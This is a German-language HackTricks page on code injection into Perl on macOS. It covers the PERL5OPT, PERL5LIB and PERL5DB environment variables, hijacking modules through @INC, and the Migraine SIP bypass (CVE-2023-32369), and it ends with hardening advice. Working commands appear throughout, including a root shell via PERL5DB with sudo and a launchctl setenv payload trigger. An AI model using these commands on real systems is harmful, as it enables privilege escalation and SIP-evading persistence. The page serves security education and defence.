# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Injection in macOS-Perl-Anwendungen

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Über die Umgebungsvariablen `PERL5OPT` und `PERL5LIB`

Mithilfe der Umgebungsvariablen **`PERL5OPT`** lässt sich **Perl** dazu bringen, beim Start des Interpreters beliebige Befehle auszuführen (sogar **bevor** die erste Zeile des Zielscripts geparst wird).  
Erstellen Sie zum Beispiel dieses Skript:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Exportieren Sie nun **die Umgebungsvariable** und führen Sie das **Perl** -Skript aus:

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Eine weitere Möglichkeit besteht darin, ein Perl-Modul zu erstellen (z. B. `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Verwenden Sie anschließend die Umgebungsvariablen, damit das Modul automatisch gefunden und geladen wird:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Weitere interessante Umgebungsvariablen

- **`PERL5DB`** – wird der Interpreter mit der Debugger-Option **`-d`** gestartet, wird der Inhalt von `PERL5DB` als Perl-Code *innerhalb* des Debugger-Kontexts ausgeführt.  
  Wenn Sie sowohl die Umgebung **als auch** die Befehlszeilenoptionen eines privilegierten Perl-Prozesses beeinflussen können, ist beispielsweise Folgendes möglich:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – unter Windows steuert diese Variable, welche Shell ausführbare Datei Perl verwendet, wenn es eine Shell starten muss. Sie wird hier nur der Vollständigkeit halber erwähnt, da sie unter macOS keine Rolle spielt.

Obwohl `PERL5DB` die Option `-d` erfordert, findet man häufig Wartungs- oder Installationsskripte, die mit aktivierter Option zu ausführlichen Diagnosezwecken als *root* ausgeführt werden. Dadurch wird die Variable zu einem möglichen Vektor für eine Rechteausweitung.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Über Abhängigkeiten (@INC-Missbrauch)

Der von Perl durchsuchte Include-Pfad (**`@INC`**) lässt sich folgendermaßen anzeigen:

```bash
perl -e 'print join("\n", @INC)'
```

Eine typische Ausgabe unter macOS 13/14 sieht so aus:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Einige der zurückgegebenen Ordner existieren gar nicht. **`/Library/Perl/5.30`** existiert jedoch, ist *nicht* durch SIP geschützt und steht *vor* den durch SIP geschützten Ordnern. Wenn Sie also als *root* schreiben können, können Sie ein bösartiges Modul (z. B. `File/Basename.pm`) ablegen, das von jedem privilegierten Skript, das dieses Modul importiert, *bevorzugt* geladen wird.

> [!WARNING]
> Zum Schreiben in `/Library/Perl` benötigen Sie weiterhin **root** . macOS zeigt außerdem eine **TCC** -Abfrage an, in der für den schreibenden Prozess *Vollzugriff auf die Festplatte* angefordert wird.

Wenn ein Skript beispielsweise **`use File::Basename;`** importiert, könnte `/Library/Perl/5.30/File/Basename.pm` mit vom Angreifer kontrolliertem Code erstellt werden.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>SIP-Umgehung über den Migrationsassistenten (CVE-2023-32369 „Migraine“)

Im Mai 2023 veröffentlichte Microsoft Informationen zu **CVE-2023-32369**, genannt **Migraine** – einer Post-Exploitation-Technik, mit der ein Angreifer mit *root* -Rechten den **System Integrity Protection (SIP) vollständig umgehen** kann.  
Die verwundbare Komponente ist **`systemmigrationd`**, ein Daemon mit der Berechtigung **`com.apple.rootless.install.heritable`**. Jeder von diesem Daemon gestartete Kindprozess erbt die Berechtigung und wird daher **außerhalb** der SIP-Beschränkungen ausgeführt.<sup>[[1]](#references)</sup>

Zu den von den Forschern identifizierten Kindprozessen gehört der von Apple signierte Interpreter:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Da Perl `PERL5OPT` und Bash `BASH_ENV` berücksichtigt, genügt es, die *Umgebung* des Daemons zu manipulieren, um beliebigen Code in einem Kontext ohne SIP-Beschränkungen auszuführen:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Wenn `migrateLocalKDC` ausgeführt wird, startet `/usr/bin/perl` mit dem schädlichen `PERL5OPT` und führt `/private/tmp/migraine.sh` aus *bevor SIP wieder aktiviert wird*. Mit diesem Skript können Sie beispielsweise eine Payload nach **`/System/Library/LaunchDaemons`** kopieren oder einem Dateielement das erweiterte Attribut `com.apple.rootless` zuweisen, um die Datei **unlöschbar** zu machen.

Apple hat das Problem in macOS **Ventura 13.4**, **Monterey 12.6.6** und **Big Sur 11.7.7** behoben, aber ältere oder nicht gepatchte Systeme bleiben anfällig.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Empfehlungen zur Absicherung

1. **Gefährliche Variablen löschen** – privilegierte Launch-Daemons oder Cron-Jobs sollten mit einer unveränderten Umgebung gestartet werden (`launchctl unsetenv PERL5OPT`, `env -i` usw.).
2. **Interpreter möglichst nicht als Root ausführen** . Verwenden Sie kompilierte Binärdateien oder entziehen Sie frühzeitig die Berechtigungen.
3. **Skripte mit `-T` (Taint-Modus) bereitstellen** , damit Perl `PERL5OPT` und andere unsichere Optionen ignoriert, wenn die Taint-Prüfung aktiviert ist.
4. **macOS auf dem neuesten Stand halten** – „Migraine“ ist in aktuellen Versionen vollständig behoben.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Microsoft Security Blog – Neue macOS-Sicherheitslücke Migraine könnte den Systemintegritätsschutz umgehen (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Teil 1 – SIP-Umgehung](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
